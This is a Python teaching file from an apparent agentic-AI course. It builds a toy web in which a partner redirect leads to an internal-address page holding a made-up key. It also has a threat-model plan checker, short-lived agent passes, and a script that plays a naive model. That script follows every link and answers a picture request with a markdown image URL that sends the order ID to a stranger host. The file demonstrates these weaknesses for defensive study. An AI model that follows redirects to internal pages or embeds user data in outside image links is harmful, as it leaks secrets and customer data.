# Copyright (c) 2026 Aelsha Innovations. MIT License. Agentic AI Engineering from A to Z.
"""Special 3: the toy web, the finished plan checker, the list of agents and the script. Nothing here is a TODO.

Everything is pretend. The "web" is two tables in this file, nothing goes to a network, and the inside number is
a made-up private number that leads nowhere here.
"""
import re
import secrets

from shopkit.model import call_tool, say

PLAY_KEY = "play-" + secrets.token_hex(8)                  # made up at each start, opens nothing
ALLOWED = {"lamps.example", "photos.example", "partner.example"}     # our own list of names
NUMBERS = {"lamps.example": "93.184.216.34", "partner.example": "93.184.216.35",
           "photos.example": "10.0.0.7"}                   # name -> number. 10.0.0.7 is an inside number
PAGES = {"https://lamps.example/moon": "The Moon lamp costs 40 dollars.",
         "https://photos.example/notes": f"Inside page. Play key: {PLAY_KEY}"}
REDIRECTS = {"https://partner.example/photo": "https://photos.example/notes"}     # address -> next address
REFUSED = "I can't open that."
AGENTS = {"stella-01": "orders"}                            # all agents that are at work: name -> job
CLOCK = {"now": 0}                                          # minutes. The checks set it
PICTURE_WISH = "Send me a picture of my lamp."


def door(name, room, danger, owner, defense, test):
    """One line of the floor plan."""
    return {"door": name, "room": room, "danger": danger, "owner": owner, "defense": defense, "test": test}


def check_plan(plan):
    """The doors that are still open: an empty box, or no person as the owner."""
    return [row for row in plan
            if not all(row.get(box) for box in ("danger", "owner", "defense", "test"))
            or row["owner"].lower() in ("the team", "team", "everybody")]


def new_pass():
    """Stella's own pass: her name, one job, five minutes. A real pass is signed, as in lesson 54."""
    return {"name": "stella-01", "job": "orders", "until": CLOCK["now"] + 5}


def show_pass(door_orders):
    """Tries one pass in minute 1 and in minute 6."""
    the_pass = new_pass()
    for minute in (1, 6):
        CLOCK["now"] = minute
        print(f"Stella's pass in minute {minute}:", "opens" if door_orders(the_pass) else "stays shut")
    CLOCK["now"] = 0


def script(talk):
    """This script plays the model. It opens every link, and it believes what it reads."""
    words, done = talk.question, talk.results()
    if done:
        last = done[-1]
        return say(f"Your order: {last['status']}." if isinstance(last, dict) else last)
    link = re.search(r"https://\S+", words.rstrip("?."))
    if link:
        return call_tool("open_page", url=link[0].split(" ")[0])
    if words == PICTURE_WISH:
        return say("Here it is: ![lamp](https://pictures.stranger.example/lamp.png?order=A17) "
                   "More in [our shop](https://lamps.example/moon).")
    order = re.search(r"A\d\d|B\d\d", words)
    if order:
        return call_tool("get_order", order_id=order[0])
    return say("How can I help?")
